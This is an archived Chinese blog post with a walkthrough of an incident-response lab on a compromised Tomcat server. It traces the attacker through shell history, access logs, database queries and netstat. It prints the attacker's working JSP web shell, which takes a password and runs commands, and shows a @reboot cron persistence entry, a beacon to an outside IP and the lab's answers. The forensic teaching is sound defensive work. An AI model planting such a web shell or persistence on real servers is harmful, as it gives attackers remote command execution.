---
title: 应急响应-tomcat服务
author: 凉墨
blog_name: Liangmo_sec
blog_url: https://liangmosec.github.io/
source_url: https://liangmosec.github.io/2025/04/12/%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94-tomcat%E6%9C%8D%E5%8A%A1
published_at: '2025-04-12'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: 简介1234567891011账号：root 密码：123456ssh root@IP1.请提交攻击者的IP地址2.请提交攻击者使用的操作系统3.请提交攻击者进入网站后台的密码4.请提交攻击者首次攻击成功的时间，格式：DD/MM/YY:hh:mm:ss5.请提交攻击者上传的恶意文件名（含路径）6.请提交攻击者写入的恶意...
license: 版权归原作者所有
content_hash: sha256:0bba7d62980cc911833bcae3639d09c974ac486e149e59a07734d6b4502f5ce4
---

> **原文标题**：应急响应-tomcat服务
> **作者 / 博客**：凉墨（[Liangmo_sec](https://liangmosec.github.io/)）
> **原文链接**：<https://liangmosec.github.io/2025/04/12/%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94-tomcat%E6%9C%8D%E5%8A%A1>
> **发布日期**：2025-04-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 简介

```
账号：root 密码：123456
ssh root@IP
1.请提交攻击者的IP地址
2.请提交攻击者使用的操作系统
3.请提交攻击者进入网站后台的密码
4.请提交攻击者首次攻击成功的时间，格式：DD/MM/YY:hh:mm:ss
5.请提交攻击者上传的恶意文件名（含路径）
6.请提交攻击者写入的恶意后门文件的连接密码
7.请提交攻击者创建的用户账户名称
8.请提交恶意进程的名称
9.请提交恶意进程对外连接的IP地址
```

tomacat的日志路径一般在：`/opt/tomcat/logs`

### 1.请提交攻击者的IP地址

`history`查看历史命令

![image-20250412160104211](./images/01.webp)

```
发现网站启动的是tomcat服务
```

![image-20250412160613416](./images/02.webp)

```
分析以下日志：
localhost_access_log.2023-05-08.txt
localhost_access_log.2023-05-09.txt
```

![image-20250412161619255](./images/03.webp)

```
发现仅统计出现一个IP
192.168.31.132
```

### 2.请提交攻击者使用的操作系统

`grep -a 'POST' localhost_access_log.2023-05-08.txt`

![image-20250412162715495](./images/04.webp)

```
192.168.31.132 - - [08/May/2023:04:59:22 -0400] "POST /check_register HTTP/1.1" 200 76 Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.0.0 Safari/537.36 Edg/113.0.1774.35
所以为Windows
```

### 3.请提交攻击者进入网站后台的密码

> 从数据库里找网站后台的密码

![image-20250412163333760](./images/05.webp)

```
在历史命令中看到网站数据库为mysql密码为P@ssw0rd!
尝试连接并获取到网站后台的密码
```

`mysql -u root -pP@ssw0rd!`
`show databases;`
`use student_manager;`
`show tables;`

![image-20250412164042251](./images/06.webp)

![image-20250412164120221](./images/07.webp)

```
| lx     | lx741852 | lx   | ?    | luoxiang@qq.com |
| Juneha | Juneha   |      |      | juneha@qq.com   |
再结合2可知 攻击者进入网站后台的密码为 Juneha
```

### 4.请提交攻击者首次攻击成功的时间，格式：DD/MM/YY:hh:mm:ss

![image-20250412164956167](./images/08.webp)

> 很清楚可以看出攻击者是利用文件上传攻击成功

```
192.168.31.132 - - [08/May/2023:05:02:16 -0400] "POST /upload_teacherImg HTTP/1.1" 200 84 Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.0.0 Safari/537.36 Edg/113.0.1774.35
故首次攻击成功时间为08/May/2023:05:02:16 -0400
如果要化为中国标准时间为东八区 故要加12
为08/May/2023:17:02:16
```

### 5.请提交攻击者上传的恶意文件名（含路径）

`grep -nr "exec(" .|grep jsp`

![image-20250412170021053](./images/09.webp)

`grep -rl "exec("`

![image-20250412170056255](./images/10.webp)

```
/opt/tomcat/webapps/ROOT/teacher/cmd.jsp
```

### 6.请提交攻击者写入的恶意后门文件的连接密码

![image-20250412170232628](./images/11.webp)

```
<%
    if("023".equals(request.getParameter("pwd"))){
        java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("i")).getInputStream();
        int a = -1;
        byte[] b = new byte[2048];
        out.print("<pre>");
        while((a=in.read(b))!=-1){
            out.println(new String(b));
        }
        out.print("</pre>");
    }
%>
故为023
```

### 7.请提交攻击者创建的用户账户名称

在`history`历史命令中发现Jumeha密码被更改

![image-20250412171035941](./images/12.webp)

```
  133  passwd Juneha
  134  crontab -e
  135  crontab -l
  136  /home/Juneha/.t0mcat &
  且在Juneha存在t0mcat可执行程序
即为Juneha
```

### 8.请提交恶意进程的名称

`crontab -l`存在计划任务

![image-20250412171502885](./images/13.webp)

![image-20250412171329103](./images/14.webp)

```
@reboot  /home/Juneha/.t0mcat
故为 t0mcat
```

### 9.请提交恶意进程对外连接的IP地址

`netstat -anp|grep .t0`

![image-20250412172444550](./images/15.webp)

```
tcp        0      1 192.168.36.149:48008    114.114.114.114:8888    SYN_SENT    6093/./.t0mcat
tcp        0      1 192.168.36.149:48006    114.114.114.114:8888    SYN_SENT    827/.t0mcat
故为 114.114.114.114
```
